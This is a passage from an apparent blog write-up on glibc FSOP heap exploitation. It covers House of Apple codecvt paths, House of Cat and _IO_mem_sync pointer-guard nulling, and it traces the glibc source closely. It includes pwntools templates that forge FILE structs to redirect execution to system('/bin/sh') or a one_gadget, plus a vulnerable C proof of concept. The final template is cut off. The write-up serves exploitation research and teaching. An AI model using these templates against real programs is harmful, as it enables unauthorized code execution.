				   &fp->_wide_data->_IO_read_end);
...

      count = _IO_SYSREAD (fp, fp->_IO_read_end,
		       fp->_IO_buf_end - fp->_IO_read_end);
...

    
```

What this does is fill up the `_wide_data`'s internal buffer with converted bytes from the regular buffer. `p->_IO_read_ptr < fp->_IO_read_end` means there's still some unconverted bytes left in `_IO_buf` that we could convert and add to our `_wide_data` buf. Then, that `__libio_codecvt_in` call is made.

```c
enum __codecvt_result
__libio_codecvt_in (struct _IO_codecvt *codecvt, __mbstate_t *statep,
		    const char *from_start, const char *from_end,
		    const char **from_stop,
		    wchar_t *to_start, wchar_t *to_end, wchar_t **to_stop)
{
  enum __codecvt_result result;

  struct __gconv_step *gs = codecvt->__cd_in.step;
  int status;
  size_t dummy;
  const unsigned char *from_start_copy = (unsigned char *) from_start;

  codecvt->__cd_in.step_data.__outbuf = (unsigned char *) to_start;
  codecvt->__cd_in.step_data.__outbufend = (unsigned char *) to_end;
  codecvt->__cd_in.step_data.__statep = statep;

  __gconv_fct fct = gs->__fct;
  if (gs->__shlib_handle != NULL)
    PTR_DEMANGLE (fct);

  status = DL_CALL_FCT (fct,
			(gs, &codecvt->__cd_in.step_data, &from_start_copy,
			 (const unsigned char *) from_end, NULL,
			 &dummy, 0, 0));

  *from_stop = (const char *) from_start_copy;
  *to_stop = (wchar_t *) codecvt->__cd_in.step_data.__outbuf;
...  

```

Since we control the `codecvt` struct, we control most of these fields, such as `fct = gs->__fct = codecvt->__cd_in.step->__fct`.

```c
# define DL_CALL_FCT(fctp, args) \
  (_dl_mcount_wrapper_check ((void *) (fctp)), (*(fctp)) args)

__BEGIN_DECLS

/* This function calls the profiling functions.  */
extern void _dl_mcount_wrapper_check (void *__selfpc) __THROW;

#  define __THROW	__attribute__ ((__nothrow__ __LEAF))
```

This seemed very strange to me, apparently in C `__THROW` means it won't throw any errors. But anyways, you can see it calls the function with its arguments. 

That means `fct` will be called with `gs` as an argument. Problem is, `gs->__shlib_handle` HAS to be null, otherwise it will do some pointer demangling stuff. And that's exactly what rdi is going to be.

Let's look at the limitations:

- `!(fp->_flags & _IO_EOF_SEEN)`

- `!(fp->_flags & _IO_NO_READS)`

- `fp->_wide_data->_IO_read_ptr >= fp->_wide_data->_IO_read_end`

- `fp->_IO_read_ptr < fp->_IO_read_end`

So the chain:

- `_IO_wfile_underflow`

  - `__libio_codecvt_in`
  
    - `*(gs->__fct)(gs)`, where `gs = codecvt->__cd_in.step`
    

But `rdi` being null is pretty awkward... luckily, some guys found this gadget:

```asm
add rdi, 0x10
jmp rcx
```

And since we control `rcx` through `_IO_read_end`, we can place a "/bin/sh" string 10 bytes after `rdi` and a system in `rcx`.

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_codecvt = 152
	_wide_data = 160
	_mode = 192
	vtable = 0xd8
	
class _IO_wide_data:
    _IO_read_ptr = 0
    _IO_read_end = 8
    _IO_read_base = 16
    _IO_write_base = 24
    _IO_write_ptr = 32
    _IO_write_end = 40
    _IO_buf_base = 48
    _IO_buf_end = 56
    _IO_codecvt = 104
    _wide_vtable = 224
    
class _IO_codecvt:
	_cd_in = 0 #type stuct _IO_iconv_t; first elem is *step
	
class _gconv_step:
	_fct = 40
	
fake_file = flat({
    File._IO_read_end: libc.sym.system, #rcx ends up here, &from_end = fp->_IO_read_ptr
	File._lock: heap, # always needs to point to *address = NULL
	File._mode: 0xffffffff,
	File._codecvt: fake_file_addr + 0x100,
	File._wide_data: fake_file_addr + 0xe0,
	File.vtable: libc.sym._IO_wfile_jumps-24, # adjust offset as needed
	# start of _wide_data
	0xe0 + _IO_wide_data._IO_read_ptr: 1,
    # start of _IO_codecvt
	0x100: fake_file_addr + 0x108, #point to gs
	#start of gs
	0x108 + 0x10: b'/bin/sh\x00', # rdi + 0x10 lands here
	0x108 + _gconv_step._fct: add_rdi_10_jmp_rcx
}, filler = b'\x00', word_size=64)

```

#### _IO_wfile_underflow_mmap -> __libio_codecvt_in

This guy belongs to the `_IO_wfile_jumps_mmap` table, you might remember him from the [House of Apple 2 exploit path](/writeup-blog/research/fsop/#_io_wfile_underflow_mmap).

```c
wint_t 
_IO_wfile_underflow_mmap (FILE *fp)
{
  struct _IO_codecvt *cd;
  const char *read_stop;

  if (__glibc_unlikely (fp->_flags & _IO_NO_READS))
    {
      fp->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return WEOF;
    }
  if (fp->_wide_data->_IO_read_ptr < fp->_wide_data->_IO_read_end)
    return *fp->_wide_data->_IO_read_ptr;

  cd = fp->_codecvt;

  /* Maybe there is something left in the external buffer.  */
  if (fp->_IO_read_ptr >= fp->_IO_read_end
      /* No.  But maybe the read buffer is not fully set up.  */
      && _IO_file_underflow_mmap (fp) == EOF)
    /* Nothing available.  _IO_file_underflow_mmap has set the EOF or error
       flags as appropriate.  */
    return WEOF;

  /* There is more in the external.  Convert it.  */
  read_stop = (const char *) fp->_IO_read_ptr;

  if (fp->_wide_data->_IO_buf_base == NULL)
    {
      /* Maybe we already have a push back pointer.  */
      if (fp->_wide_data->_IO_save_base != NULL)
	{
	  free (fp->_wide_data->_IO_save_base);
	  fp->_flags &= ~_IO_IN_BACKUP;
	}
      _IO_wdoallocbuf (fp);
    }

  fp->_wide_data->_IO_last_state = fp->_wide_data->_IO_state;
  fp->_wide_data->_IO_read_base = fp->_wide_data->_IO_read_ptr =
    fp->_wide_data->_IO_buf_base;
  __libio_codecvt_in (cd, &fp->_wide_data->_IO_state,
		      fp->_IO_read_ptr, fp->_IO_read_end,
		      &read_stop,
		      fp->_wide_data->_IO_read_ptr,
		      fp->_wide_data->_IO_buf_end,
		      &fp->_wide_data->_IO_read_end);

...

```

So if you manage to miss the `_IO_wdoallocbuf`, you get another chance a little later in `__libio_codecvt_in`. It's pretty much the same thing as above.

Conditions are:

- `!(fp->_flags & _IO_NO_READS)`

- `fp->_wide_data->_IO_read_ptr >= fp->_wide_data->_IO_read_end`

- `fp->_IO_read_ptr < fp->_IO_read_end`

- `!(fp->_wide_data->_IO_buf_base == NULL)`

I won't include a template for this since it's redundant, the only thing that needs changing is the `_wide_data->_IO_buf_base` not being null.

#### _IO_wfile_sync,_IO_new_file_sync -> __libio_codecvt_out
     

`_IO_wfile_sync`/`_IO_new_file_sync` are used to seek back into the file. As you already know, glibc reads more bytes than it needs into the `_IO_buf` for efficiency.

A sync function just syncs the file's position with the `_IO_read/write` ptr. It calculates how many bytes we actually consumed from the read buffer, and subtracts the rest of them (the unread but requested bytes) from the kernel offset of the file.

This is done so further operations like seeking with `fseek` will behave properly.

Following the `_IO_wfile_sync` path:

```c
wint_t
_IO_wfile_sync (FILE *fp)
{
  ssize_t delta;
  wint_t retval = 0;

  /*    char* ptr = cur_ptr(); */
  if (fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base)
    if (_IO_do_flush (fp))
      return WEOF;
...

#define _IO_do_flush(_f) \
  ((_f)->_mode <= 0							      \
   ? _IO_do_write(_f, (_f)->_IO_write_base,				      \
		  (_f)->_IO_write_ptr-(_f)->_IO_write_base)		      \
   : _IO_wdo_write(_f, (_f)->_wide_data->_IO_write_base,		      \
		   ((_f)->_wide_data->_IO_write_ptr			      \
		    - (_f)->_wide_data->_IO_write_base)))
	
```

If the `_IO_buf` buffer is full, `_IO_new_do_write` gets called to flush it (the path that actually calls `_IO_SYSWRITE `). (Otherwise for the wide function, if we have space for at least one multibyte character, we're going to start converting data from `_wide_data`'s buf to the normal buf.)

The normal `_IO_new_file_sync` path also calls `_IO_do_flush`:

```c
int
_IO_new_file_sync (_IO_FILE *fp)
{
  _IO_ssize_t delta;
  int retval = 0;

  /*    char* ptr = cur_ptr(); */
  if (fp->_IO_write_ptr > fp->_IO_write_base)
    if (_IO_do_flush(fp)) return EOF;
    
```

The only difference is that they come from different vtables; the `_IO_wdo_write` gets triggered for both as long as `_mode` is > 0 for wide.

```c
int
_IO_wdo_write (FILE *fp, const wchar_t *data, size_t to_do)
{
  struct _IO_codecvt *cc = fp->_codecvt;

  if (to_do > 0)
    {
      if (fp->_IO_write_end == fp->_IO_write_ptr
	  && fp->_IO_write_end != fp->_IO_write_base)
	{
	  if (_IO_new_do_write (fp, fp->_IO_write_base,
				fp->_IO_write_ptr - fp->_IO_write_base) == EOF)
	    return WEOF;
	}
	

      do
	{
	  enum __codecvt_result result;
	  const wchar_t *new_data;
	  char mb_buf[MB_LEN_MAX];
	  char *write_base, *write_ptr, *buf_end;

	  if (fp->_IO_write_ptr - fp->_IO_write_base < sizeof (mb_buf))
	    {
	      /* Make sure we have room for at least one multibyte
		 character.  */
	      write_ptr = write_base = mb_buf;
	      buf_end = mb_buf + sizeof (mb_buf);
	    }
	  else
	    {
	      write_ptr = fp->_IO_write_ptr;
	      write_base = fp->_IO_write_base;
	      buf_end = fp->_IO_buf_end;
	    }

	  /* Now convert from the internal format into the external buffer.  */
	  result = __libio_codecvt_out (cc, &fp->_wide_data->_IO_state,
					data, data + to_do, &new_data,
					write_ptr,
					buf_end,
					&write_ptr);
...
```

The function below converts wchars to multibytes, the opposite of `__libio_codecvt_in`.

```c
enum __codecvt_result
__libio_codecvt_out (struct _IO_codecvt *codecvt, __mbstate_t *statep,
		     const wchar_t *from_start, const wchar_t *from_end,
		     const wchar_t **from_stop, char *to_start, char *to_end,
		     char **to_stop)
{
  enum __codecvt_result result;

  struct __gconv_step *gs = codecvt->__cd_out.step;
  int status;
  size_t dummy;
  const unsigned char *from_start_copy = (unsigned char *) from_start;

  codecvt->__cd_out.step_data.__outbuf = (unsigned char *) to_start;
  codecvt->__cd_out.step_data.__outbufend = (unsigned char *) to_end;
  codecvt->__cd_out.step_data.__statep = statep;

  __gconv_fct fct = gs->__fct;
  if (gs->__shlib_handle != NULL)
    PTR_DEMANGLE (fct);

  status = DL_CALL_FCT (fct,
			(gs, &codecvt->__cd_out.step_data, &from_start_copy,
			 (const unsigned char *) from_end, NULL,
			 &dummy, 0, 0));
			 
```

Looks similar to our previous exploit, except instead of `codecvt->__cd_in.step` we're going with `codecvt->__cd_out.step` for `gs`.

The criteria for this:

- `fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base`

- `fp->_IO_write_end == fp->_IO_write_ptr` or `fp->_IO_write_end == fp->_IO_write_base`

- `_mode` > 0

- `_wide_data->_IO_write_ptr - _wide_data->_IO_write_base` = `todo` > 0

However, `_mode` being greater than 0 introduces a problem; we can't use functions like `fwrite` or `printf` to trigger a vtable field anymore, because it's going to be considered wide oriented.

This function chain is this:

- `_IO_wfile_sync`/`_IO_new_file_sync`

  - `_IO_do_flush`
  
    - `_IO_wdo_write`
    
      - `__libio_codecvt_out`
      
        - `*(gs->__fct)(gs)`, where `codecvt->__cd_out.step`

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_codecvt = 152
	_wide_data = 160
	_mode = 192
	vtable = 0xd8
	
class _IO_wide_data:
    _IO_read_ptr = 0
    _IO_read_end = 8
    _IO_read_base = 16
    _IO_write_base = 24
    _IO_write_ptr = 32
    _IO_write_end = 40
    _IO_buf_base = 48
    _IO_buf_end = 56
    _IO_codecvt = 104
    _wide_vtable = 224
    
class _IO_codecvt:
	_cd_in = 0 #type stuct _IO_iconv_t; first elem is *step
	_cd_out = 56
	
class _gconv_step:
	_fct = 40
	
fake_file = flat({
	File._lock: heap, # always needs to point to *address = NULL
	File._mode: 1,
	File._codecvt: fake_file_addr + 0x100,
	File._wide_data: fake_file_addr + 0xe0,
	File.vtable: libc.sym._IO_wfile_jumps-24, # adjust offset as needed
	# start of _wide_data
	0xe0 + _IO_wide_data._IO_write_ptr: 1,
    # start of _IO_codecvt
	0x100 + _IO_codecvt._cd_out: fake_file_addr + 0x108, #point to gs
	#start of gs
	0x108 + _gconv_step._fct: 0xdeadbeef
}, filler = b'\x00', word_size=64)

```

#### _IO_wfile_sync -> __libio_codecvt_length

Let's take another *better* look at `_IO_wfile_sync`:

```c
wint_t
_IO_wfile_sync (FILE *fp)
{
  ssize_t delta;
  wint_t retval = 0;

  /*    char* ptr = cur_ptr(); */
  if (fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base)
    if (_IO_do_flush (fp))
      return WEOF;
  delta = fp->_wide_data->_IO_read_ptr - fp->_wide_data->_IO_read_end;
  if (delta != 0)
    {
      /* We have to find out how many bytes we have to go back in the
	 external buffer.  */
      struct _IO_codecvt *cv = fp->_codecvt;
      off64_t new_pos;

      int clen = __libio_codecvt_encoding (cv);
      
      if (clen > 0)
	/* It is easy, a fixed number of input bytes are used for each
	   wide character.  */
	delta *= clen;
      else
	{
	  /* We have to find out the hard way how much to back off.
	     To do this we determine how much input we needed to
	     generate the wide characters up to the current reading
	     position.  */
	  int nread;
	  size_t wnread = (fp->_wide_data->_IO_read_ptr
			   - fp->_wide_data->_IO_read_base);
	  fp->_wide_data->_IO_state = fp->_wide_data->_IO_last_state;
	  nread = __libio_codecvt_length (cv, &fp->_wide_data->_IO_state,
					  fp->_IO_read_base,
					  fp->_IO_read_end, wnread);

```

If the `_wide_data` write ptrs don't meet the first condition, we don't enter `_IO_do_flush`. 

Instead, we're going to calculate how much further back we need to seek in the file descriptor; the extra bytes we read for efficieny advanced the kernel's file position pointer beyond how much we actually read.

But first it needs to convert the `wchar_t` to multibytes, to calculate the correct number of bytes.

`clen` is the amount of bytes each character occupies. It only returns a positive value if all the characters occupy the same amount of bytes, in which case it's easy to determine how much you need to back off.

```c
int
__libio_codecvt_encoding (struct _IO_codecvt *codecvt)
{
  /* See whether the encoding is stateful.  */
  if (codecvt->__cd_in.step->__stateful)
    return -1;
  /* Fortunately not.  Now determine the input bytes for the conversion
     necessary for each wide character.  */
  if (codecvt->__cd_in.step->__min_needed_from
      != codecvt->__cd_in.step->__max_needed_from)
    /* Not a constant value.  */
    return 0;

  return codecvt->__cd_in.step->__min_needed_from;
}
```

If that fails, `__libio_codecvt_length` is calculated.

```c
int
__libio_codecvt_length (struct _IO_codecvt *codecvt, __mbstate_t *statep,
			const char *from_start, const char *from_end,
			size_t max)
{
  int result;
  const unsigned char *cp = (const unsigned char *) from_start;
  wchar_t to_buf[max];
  struct __gconv_step *gs = codecvt->__cd_in.step;
  size_t dummy;

  codecvt->__cd_in.step_data.__outbuf = (unsigned char *) to_buf;
  codecvt->__cd_in.step_data.__outbufend = (unsigned char *) &to_buf[max];
  codecvt->__cd_in.step_data.__statep = statep;

  __gconv_fct fct = gs->__fct;
  if (gs->__shlib_handle != NULL)
    PTR_DEMANGLE (fct);

  DL_CALL_FCT (fct,
	       (gs, &codecvt->__cd_in.step_data, &cp,
		(const unsigned char *) from_end, NULL,
		&dummy, 0, 0));
```

The conditions are:

- `fp->_wide_data->_IO_write_ptr <= fp->_wide_data->_IO_write_base`

- `fp->_wide_data->_IO_read_ptr != fp->_wide_data->_IO_read_end`

- `clen = codecvt->__cd_in.step->__min_needed_from <= 0`

- `gs->__shlib_handle == NULL`

`gs` ends up at the first argument again, as null.

- `__libio_codecvt_encoding` must return `< 0` so either:

  - `codecvt->__cd_in.step->__stateful != NULL`
  
  - `codecvt->__cd_in.step->__min_needed_from < 0`
  
The chain:

- `_IO_wfile_sync`

  - `__libio_codecvt_length`
  
    - `*(gs->__fct)(gs)` where `gs = fp->_codecvt->__cd_in.step`

The principle is the same as the other exploits'.

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_codecvt = 152
	_wide_data = 160
	_mode = 192
	vtable = 0xd8
	
class _IO_wide_data:
    _IO_read_ptr = 0
    _IO_read_end = 8
    _IO_read_base = 16
    _IO_write_base = 24
    _IO_write_ptr = 32
    _IO_write_end = 40
    _IO_buf_base = 48
    _IO_buf_end = 56
    _IO_codecvt = 104
    _wide_vtable = 224
    
class _IO_codecvt:
	_cd_in = 0 #type stuct _IO_iconv_t; first elem is *step
	_cd_out = 56
	
	
class _gconv_step:
	_fct = 40
	__min_needed_from = 72
	
fake_file = flat({
    File._IO_read_end: libc.sym.system, #rcx ends up here, &from_end = fp->_IO_read_ptr
	File._lock: heap, # always needs to point to *address = NULL
	File._codecvt: fake_file_addr + 0x100,
	File._wide_data: fake_file_addr + 0xe0,
	File.vtable: libc.sym._IO_wfile_jumps+40, # adjust offset as needed
	# start of _wide_data
    0xe0 + _IO_wide_data._IO_read_ptr: 1,
	0xe0 + _IO_wide_data._IO_write_base: 1,
    # start of _IO_codecvt
	0x100 + _IO_codecvt._cd_in: fake_file_addr + 0x118, #__cd_in = point to gs
	#start of gs 
	0x118 + _gconv_step._fct: add_rdi_10_jmp_rcx
	0x118 + _gconv_step._min_needed_from -0x10: 0xcaca
}, filler = b'\x00', word_size=64)


```

### House of Cat

#### _IO_switch_to_wget_mode

This is very similar to the previous House of Apple exploits. It's actually called in one of the [House of Apple 2 codepaths](/writeup-blog/research/fsop/#_io_wdefault_xsgetn), through `__wunderflow`. But House of Cat focuses on another way to get `_IO_switch_to_wget_mode` called.

This function is also triggered through `_IO_wfile_seekoff`, which is a vtable entry in:

- `_IO_wfile_jumps_maybe_mmap`

- `_IO_wfile_jumps_mmap`

- `_IO_wfile_jumps`.

```c
_IO_off64_t
_IO_wfile_seekoff (_IO_FILE *fp, _IO_off64_t offset, int dir, int mode)
{
  _IO_off64_t result;
  _IO_off64_t delta, new_offset;
  long int count;

  /* Short-circuit into a separate function.  We don't want to mix any
     functionality and we don't want to touch anything inside the FILE
     object. */
  if (mode == 0)
    return do_ftell_wide (fp);

  /* POSIX.1 8.2.3.7 says that after a call the fflush() the file
     offset of the underlying file must be exact.  */
  int must_be_exact = ((fp->_wide_data->_IO_read_base
			== fp->_wide_data->_IO_read_end)
		       && (fp->_wide_data->_IO_write_base
			   == fp->_wide_data->_IO_write_ptr));

  bool was_writing = ((fp->_wide_data->_IO_write_ptr
		       > fp->_wide_data->_IO_write_base)
		      || _IO_in_put_mode (fp));

  /* Flush unwritten characters.
     (This may do an unneeded write if we seek within the buffer.
     But to be able to switch to reading, we would need to set
     egptr to pptr.  That can't be done in the current design,
     which assumes file_ptr() is eGptr.  Anyway, since we probably
     end up flushing when we close(), it doesn't make much difference.)
     FIXME: simulate mem-mapped files. */
  if (was_writing && _IO_switch_to_wget_mode (fp))
    return WEOF;
    ...
```

This is a seeking function, landing on the `__seekoff` field of the vtables. However, this is more complex than its non-wide version because it has to deal with byte to `wchar_t` converions.

The regular `_IO_new_file_seekoff` function has it much easier, so I'll explain what that does, and skip over the conversion math of its wide sister function. 

First, there is a *tell* path, which just returns the current position in the file (through `_offset`), and then it substracts what is buffered but unconsumed (what is inside our buffer, `_IO_read_end` - `_IO_read_ptr` or `_IO_write_end` - `_IO_write_base`).

Then, it flushes all pending input (`_IO_read_ptr` - `_IO_read_base` / `_IO_write_ptr` - `_IO_write_base`).

Also, a nice optimisation is that if the length of seeking requested was already consumed into the read/write buffer, it doesn't need to call `_IO_SYSSEEK`; it can just move the `_IO_write_ptr`/`_IO_read_ptr` forwards. Otherwise, it has to completely reset the read/write buffers.

Now, back to `_IO_wfile_seekoff`. The part that interests us is the call to `_IO_switch_to_wget_mode`; this checks if there is data to flush inside of the write buffer, and if so, calls `_IO_switch_to_wget_mode` to flush it.

```c
int
_IO_switch_to_wget_mode (_IO_FILE *fp)
{
  if (fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base)
    if ((wint_t)_IO_WOVERFLOW (fp, WEOF) == WEOF)
      return EOF;
...
```

And this calls `_IO_WOVERFLOW`! I think you know where this is going.

To recap, we need to following:

- `mode != 0 `

- `_wide_data->_IO_write_ptr > _wide_data->_IO_write_base`

And the final chain:

- `_IO_wfile_seekoff`

  - `_IO_switch_to_wget_mode`
  
    - `_IO_WOVERFLOW`
    
      - `*(fp->_wide_data->_wide_vtable + 0x18)(fp)`


#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_codecvt = 152
	_wide_data = 160
	_mode = 192
	vtable = 0xd8
	
class _IO_wide_data:
    _IO_read_ptr = 0
    _IO_read_end = 8
    _IO_read_base = 16
    _IO_write_base = 24
    _IO_write_ptr = 32
    _IO_write_end = 40
    _IO_buf_base = 48
    _IO_buf_end = 56
    _IO_codecvt = 104
    _wide_vtable = 224
    	
fake_file = flat({
    File.flags: b'/bin/sh\x00',
	File._lock: heap, # always needs to point to *address = NULL
	File._wide_data: fake_file_addr + 0xe0,
	File.vtable: libc.sym._IO_wfile_jumps+16, # adjust offset as needed
	# start of _wide_data
	0xe0 + _IO_wide_data._IO_write_base: 1,
	0xe0 + _IO_wide_data._IO_write_ptr: 2,
   	0xe0 + _IO_wide_data._wide_vtable: fake_file_addr + 0x108 - 0x18,
   	# offset of __overflow is 0x18
   	0x108: libc.sym.system
}, filler = b'\x00', word_size=64)

```

---

### _IO_mem_sync

Until now, most of the exploits leveraged different vtables that passed the 2.24 address range check. These following techniques were interesting to me because they focused more on trying to bypass the first check, which I haven't really seen anywhere else.

This time we're focusing on the `_IO_mem_jumps` vtable.

That's used by the `_IO_FILE_memstream` struct:

```c
struct _IO_FILE_memstream
{
  _IO_strfile _sf;
  char **bufloc;
  size_t *sizeloc;
};

```

This is an extension of the `_IO_strfile` struct, adding the `bufloc` and `sizeloc` fields to it; This is how they're initialized:

```c
char *buf, size_t len;
FILE *f = open_memstream(&buf, &len);

```

I didn't really get the difference between an `_IO_strfile` and `_IO_FILE_memstream`, so I'll explain that in a few words.

`_IO_strfile` is what `sprintf`/`snprintf`/`vsnprintf` use under the hood, where we own the buffer and we know where it is:

```c
char buf[100];
snprintf(buf, sizeof(buf), "x=%d", 42);

```

Here, an `_IO_strnfile` (same as `_IO_strfile`, but padded by an `overflow_buf`) is used for `buf`. In this case, output is limited to 100. 

But `_IO_FILE_memstream` will create the buffer for you, place it on the heap and return a pointer to it. There is no size limit this time:

```c
char *buf, size_t len;
FILE *f = open_memstream(&buf, &len);
fprintf(f, "x=%d", 42);
fclose(f);
//now buf points at heap string, and we need to free it
//also len holds its length

```

Now let's see what `_IO_mem_sync` does:

```c
static int
_IO_mem_sync (_IO_FILE *fp)
{
  struct _IO_FILE_memstream *mp = (struct _IO_FILE_memstream *) fp;

  if (fp->_IO_write_ptr == fp->_IO_write_end)
    {
      _IO_str_overflow (fp, '\0');
      --fp->_IO_write_ptr;
    }

  *mp->bufloc = fp->_IO_write_base;
  *mp->sizeloc = fp->_IO_write_ptr - fp->_IO_write_base;

  return 0;
}

```

Pretty straightforward, it checks if the buffer is completely full, in which case there would be no room for the terminating null byte; it will then call `_IO_str_overflow` to realloc the buffer, making space for the '\0', and adjusts the `_IO_write_ptr` to not include it.

Then it actually *syncs* the `bufloc` and `sizeloc` fields to reflect the changes in our buffer.

The primitive here is the two writes into `bufloc` and `sizeloc`, which are technically fields we control.

This means we can write into the GOT or hooks, *but*... we can also keep using FSOP. You know what they say, when in Rome...

There are a couple of other exploitation paths described in the [FSOP Again](https://github.com/un1c0rn-the-pwnie/FSOPAgain) article by *un1c0rn-the-pwnie*. 

The first technique is using the writes to null out the pointer guard, and then using a mangled function to redirect execution to a one_gadget.

#### Pointer guards & TLS

To understand the techniques in this section, you should know a little bit about pointer guards and the TLS. I suggest reading [this article](https://chao-tic.github.io/blog/2018/12/25/tls#:~:text=The%20dtv%20t%20is%20a%20member%20variable%20of%20tcbheader_t,%20which) for a better understanding of it, but I'll provide a TLDR below as well.

Pointer guards are exploit mitigation techniques that are used to protect function pointers stored in writeable memory, specifically exit handlers like `atexit`/`__cxa_atexit`. Overwriting them could redirect execution. So `glibc` *mangles* them before storing them, using these macros:

```c
#  define PTR_MANGLE(reg)	xor __pointer_chk_guard_local(%rip), reg;    \
				rol $2*LP_SIZE+1, reg
#  define PTR_DEMANGLE(reg)	ror $2*LP_SIZE+1, reg;			     \
				xor __pointer_chk_guard_local(%rip), reg
				
...

#ifdef __ASSEMBLER__
# define LP_SIZE 8
				
```

Or more plainly:

```c
PTR_MANGLE(p):   p = rol( p XOR pointer_guard, 17 )
PTR_DEMANGLE(p): p = ror( p, 17 ) XOR pointer_guard

```

Each thread has its own local pointer guard, generated at start from the kernel-supplied `AT_RANDOM` bytes (this is also where the canary is generated from). For us to bypass this mechanism, we need to know the pointer guard, which lives in the TLS.

The TLS (Thread-Local Storage) is per-thread memory, which can be accessed through the `fs` register; `fs`'s base points to the TCB (Thread Control Block). Here is how the struct looks:

```c
typedef struct
{
  void *tcb;		/* Pointer to the TCB.  Not necessarily the
			   thread descriptor used by libpthread.  */
  dtv_t *dtv;
  void *self;		/* Pointer to the thread descriptor.  */
  int multiple_threads;
  int gscope_flag;
  uintptr_t sysinfo;
  uintptr_t stack_guard; //fs:0x28
  uintptr_t pointer_guard; //fs:0x30
  unsigned long int unused_vgetcpu_cache[2];
  ...
} tcbhead_t;
```

---

#### Method 1

So back to our exploit; If we can null out the pointer guard with our first arbitrary write, we can target absolutely any mangled pointer then with the second write!

When `exit` is called, it will in turn call all of the handlers registered with `atexit` and `on_exit`, and then a list of registered handlers rooted at `__exit_funcs`. 

This is a more complex process, so I will only include the relevant parts.

Initially, `__exit_funcs` points to a static block called `initial`, which looks like this:

```zsh {linenos=false}
pwndbg> p initial                                                                                                                             
$6 = {                                                                                                                                        
  next = 0x0,                                                                                                                                 
  idx = 0x1,                                                                                                                                  
  fns = {{                                                                                                                                    
      flavor = 0x4,                                                                                                                           
      func = {                                                                                                                                
        at = 0x262a76e5ac66fc07,                                                                                                              
        on = {
          fn = 0x262a76e5ac66fc07,
          arg = 0x0
        },
        cxa = {
          fn = 0x262a76e5ac66fc07,
          arg = 0x0,
          dso_handle = 0x0
        }
      }
    },
```

As you can see, each entry has a *flavor* (`ef_free`, `ef_us`, `ef_at`...), a function pointer and (sometimes) an argument. 

Each of the `fns` is a union of three functions; `at`, `on` and `cxa`.

The `at` function field of the first one of the `fns` lands on offset 24 from `initial`.

```zsh {linenos=false}
$8 = void
pwndbg> ptype /o initial
/* offset      |    size */  type = struct exit_function_list {
/*      0      |       8 */    exit_function_list *next;
/*      8      |       8 */    size_t idx;
/*     16      |    1024 */    exit_function fns[32];

                               /* total size (bytes): 1040 */
                             }
pwndbg> ptype /o initial.fns
type = struct exit_function {
/*      0      |       8 */    long flavor;
/*      8      |      24 */    union {
/*                     8 */        void (*at)(void);
/*                    16 */        struct {
/*      8      |       8 */            void (*fn)(int, void *);
/*     16      |       8 */            void *arg;

                                       /* total size (bytes):   16 */
                                   } on;
/*                    24 */        struct {
/*      8      |       8 */            void (*fn)(void *, int);
/*     16      |       8 */            void *arg;
/*     24      |       8 */            void *dso_handle;

                                       /* total size (bytes):   24 */
                                   } cxa;

```

So, we're going to target `at` this time.

I'm going to showcase a PoC very similar to the one featured in the repo. 

The source code:

```c
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>

int main() {
  FILE *fp;
  char* buffer = (char*) malloc(0x18);
  fp = fopen("/dev/null", "r");
  printf("puts: %p\n", puts);
  printf("heap: %p\n", buffer - 16);
  puts("enter your buffer overflow: ");
  
  read(0, buffer, 0x300);
  fgets(buffer, 8, fp);
  fclose(fp);
  return 0;
}
```

We open a new file, overwrite its fields, and reach the primitive through `_IO_getline_info`, called by `fgets`.

```c
size_t
_IO_getline_info (FILE *fp, char *buf, size_t n, int delim,
		  int extract_delim, int *eof)
{
  char *ptr = buf;
  if (eof != NULL)
    *eof = 0;
  if (__builtin_expect (fp->_mode, -1) == 0)
    _IO_fwide (fp, -1);
  while (n != 0)
    {
      ssize_t len = fp->_IO_read_end - fp->_IO_read_ptr;
      if (len <= 0)
	{
	  int c = __uflow (fp);
	  //some unimportant stuff here
	  *ptr++ = c;
	  n--;
	}
...
```

This triggers `__uflow`, which we covered earlier in the article. Them, we can jump into `_IO_mem_sync` by shifting the vtable.

As you can see, `__uflow` is triggered *n* times.

After our successful overwrites, `fclose` is called in main. Normally, this will trigger the `finish` vtable field, but since we shifted the table forwards by 8*7, it will reach `_IO_str_seekoff` instead.

Since we really just want to reach the `__run_exit_handlers`, all we need to do is not crash here. If `mode` is 0 (which, why wouldn't it be in this case) you shouldn't run into problems.

---

Also, a little side note; `_IO_cleanup` runs *after* the `__run_exit_handlers` loop is finished. So an `_IO_list_all` overwrite to `fflush(stderr)` in `_IO_cleanup` is completely useless here. We want our overwrites to be finished before the `__run_exit_handlers` runs, otherwise they'd be in vain.

---

Finally, ` __run_exit_handlers` will load and demangle the function at `initial+24`. Sadly, this has to be a one_gadget since `rdi` will be null at the moment of execution.

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_lock = 136
	_offset = 144
	_wide_data = 160
